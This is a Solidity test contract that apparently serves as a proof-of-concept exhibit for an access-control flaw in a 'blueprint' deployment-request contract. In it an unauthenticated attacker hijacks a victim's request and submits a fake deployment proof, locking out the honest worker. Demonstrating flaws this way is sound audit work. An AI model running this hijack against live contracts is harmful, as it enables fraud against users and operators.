// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9001_L08_r1 is ExhibitHarness {
    address victim = makeAddr("victim");
    address honestWorker = makeAddr("honestWorker");
    address attackerEOA = makeAddr("attackerEOA");

    function _mkRequest(address who, bytes32 pid) private returns (bytes32 reqId) {
        vm.prank(who);
        reqId = blueprint.createProjectIDAndDeploymentRequest(pid, "proposal", "https://server");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(attackerEOA);
        _victim(victim);
        _protocol(address(blueprint));

        bytes32 pid1 = keccak256("project1");
        bytes32 pid2 = keccak256("project2");
        bytes32 req1 = _mkRequest(victim, pid1);
        bytes32 req2 = _mkRequest(victim, pid2);

        // probe before: honest worker picks up a fresh request - must succeed
        vm.prank(honestWorker);
        bool okBefore = blueprint.submitDeploymentRequest(pid1, req1);
        assertTrue(okBefore, "probe before failed");

        // attack: unauthenticated attacker hijacks the fresh request2
        vm.prank(attackerEOA);
        bool picked = blueprint.submitDeploymentRequest(pid2, req2);
        assertTrue(picked, "attacker pickup failed");

        // attacker records a fraudulent proof of deployment
        vm.prank(attackerEOA);
        blueprint.submitProofOfDeployment(pid2, req2, "FAKE_PROOF_BY_ATTACKER");
        assertEq(blueprint.getDeploymentProof(req2), "FAKE_PROOF_BY_ATTACKER", "proof not hijacked");

        // probe after: honest worker tries to pick up the fresh request2 - now blocked
        (bool okAfter, ) = address(blueprint).call(
            abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, pid2, req2)
        );
        vm.prank(honestWorker);
        try blueprint.submitDeploymentRequest(pid2, req2) returns (bool) {
            okAfter = true;
        } catch {
            okAfter = false;
        }
        assertFalse(okAfter, "honest worker not blocked");
    }
}
